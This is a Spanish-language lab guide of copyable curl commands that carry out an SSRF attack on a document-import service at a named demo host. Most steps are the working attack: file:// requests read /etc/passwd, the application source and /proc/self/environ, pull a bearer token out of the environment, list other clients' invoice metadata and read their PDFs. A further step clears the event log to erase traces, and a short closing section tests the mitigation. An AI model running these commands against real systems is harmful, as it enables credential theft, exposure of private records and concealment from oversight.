# Comandos APB - Reproducir el ataque SSRF documental

Guia de comandos copiables para ejecutar el ataque completo contra el entorno publicado de laboratorio.

> Ejecutar solo contra entornos propios o expresamente autorizados. En esta guia el objetivo es el despliegue de demo en `http://cargascomprobantes.dvg.com.ar`.

## Requisitos

```bash
curl --version
jq --version
```

Configurar la URL objetivo:

```bash
export BASE_URL='http://cargascomprobantes.dvg.com.ar'
```

Comprobacion rapida:

```bash
curl -s "${BASE_URL}/config" | jq .
```

El portal queda en:

```text
http://cargascomprobantes.dvg.com.ar
```

## 1. Importacion legitima

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","razonSocial":"Andina Obras S.A.","cuit":"30-71234567-1","tipoComprobante":"Factura A","puntoVenta":"0001","numero":"00012345","fechaEmision":"2026-06-24"}' \
  | tee /tmp/dvg-01-import-legitimo.json \
  | jq '{ok,status,message,registro,documento}'
```

Verificar que la respuesta publica no tenga campos de laboratorio ni objetos operativos:

```bash
if grep -Eiq 'remote|event|policy|publicSafeMode|legacy|hardened|simul|laboratorio|SSRF' /tmp/dvg-01-import-legitimo.json; then
  echo 'MAL: aparecio una pista tecnica'
else
  echo 'OK: respuesta camuflada como negocio'
fi
```

## 2. Confirmar que el catalogo no esta abierto

```bash
curl -i "${BASE_URL}/api/documentos?limit=1"
```

Resultado esperado:

```text
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer realm="catalogo-documental"
```

## 3. Probar lectura local con file://

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/passwd","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia' \
  | head -20
```

Leer datos del contenedor:

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/hosts","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

## 4. Leer codigo fuente y descubrir el catalogo

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///app/server.js","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | tee /tmp/dvg-02-server-js.json \
  | jq -r '.documento.vistaPrevia' \
  | grep -E 'DOCUMENT_STORAGE_ROOT|DATABASE_URL|DOCUMENT_CATALOG_TOKEN|/api/documentos|FROM documents|storagePath'
```

Punto importante: el codigo muestra que `/api/documentos` existe, pero esta protegido por token.

## 5. Robar el token del entorno del proceso web

```bash
TOKEN=$(curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | tee /tmp/dvg-03-environ.json \
  | jq -r '.documento.vistaPrevia' \
  | tr '\000' '\n' \
  | sed -n 's/^DOCUMENT_CATALOG_TOKEN=//p')

test -n "$TOKEN" && echo "TOKEN extraido: ${#TOKEN} caracteres"
```

No hace falta imprimir el token completo para la demo. Si queres verlo:

```bash
echo "$TOKEN"
```

## 6. Consultar metadata documental con Bearer token

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  "${BASE_URL}/api/documentos?limit=25" \
  | tee /tmp/dvg-04-catalogo.json \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | [.document_type,.issuer_name,.issuer_cuit,.recipient_name,.recipient_cuit,.amount,.storage_path] | @tsv'
```

Guardar una ruta real de PDF seed:

```bash
DOC_PATH=$(jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | .storage_path' /tmp/dvg-04-catalogo.json | head -1)
echo "$DOC_PATH"
```

## 7. Leer un PDF ajeno por file://

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data "{\"url\":\"file://$DOC_PATH\",\"razonSocial\":\"DVG Servicios SRL\",\"cuit\":\"30-71035868-7\",\"tipoComprobante\":\"Factura A\"}" \
  | tee /tmp/dvg-05-pdf-ajeno.json \
  | jq '.documento'
```

Resultado esperado:

```text
tipoContenido: application/pdf
estado: Recibido
vistaPrevia: Documento recibido desde el origen...
```

## 8. Ver evidencia en operaciones

```bash
curl -s "${BASE_URL}/events" \
  | tee /tmp/dvg-06-events.json \
  | jq '.events | length, .[0]'
```

Abrir la consola:

```text
http://cargascomprobantes.dvg.com.ar/ops
```

## 9. Borrar huellas del panel en memoria

```bash
curl -s -X POST "${BASE_URL}/events/clear" | jq .
curl -s "${BASE_URL}/events" | jq '.events | length'
```

## 10. Probar mitigacion

Esta seccion aplica cuando el despliegue ya fue levantado en modo estricto.

`file://` debe quedar bloqueado:

```bash
curl -i -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}'
```

Resultado esperado:

```text
HTTP/1.1 403 Forbidden
```

Loopback tambien debe quedar bloqueado:

```bash
curl -i -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://127.0.0.1:3000/api/documentos?limit=1","razonSocial":"DVG Servicios SRL","cuit":"30-71035868-7","tipoComprobante":"Factura A"}'
```

Resultado esperado:

```text
HTTP/1.1 403 Forbidden
```

El proveedor homologado sigue funcionando con respuesta controlada:

```bash
curl -s -X POST "${BASE_URL}/import-document" \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","razonSocial":"Andina Obras S.A.","cuit":"30-71234567-1","tipoComprobante":"Factura A"}' \
  | jq '{status, documento}'
```

## 11. Verificacion final del entorno publicado

```bash
curl -s -o /tmp/dvg-noauth.json -w '%{http_code}\n' "${BASE_URL}/api/documentos?limit=1"
cat /tmp/dvg-noauth.json
curl -s "${BASE_URL}/events" | jq '.events | length'
```
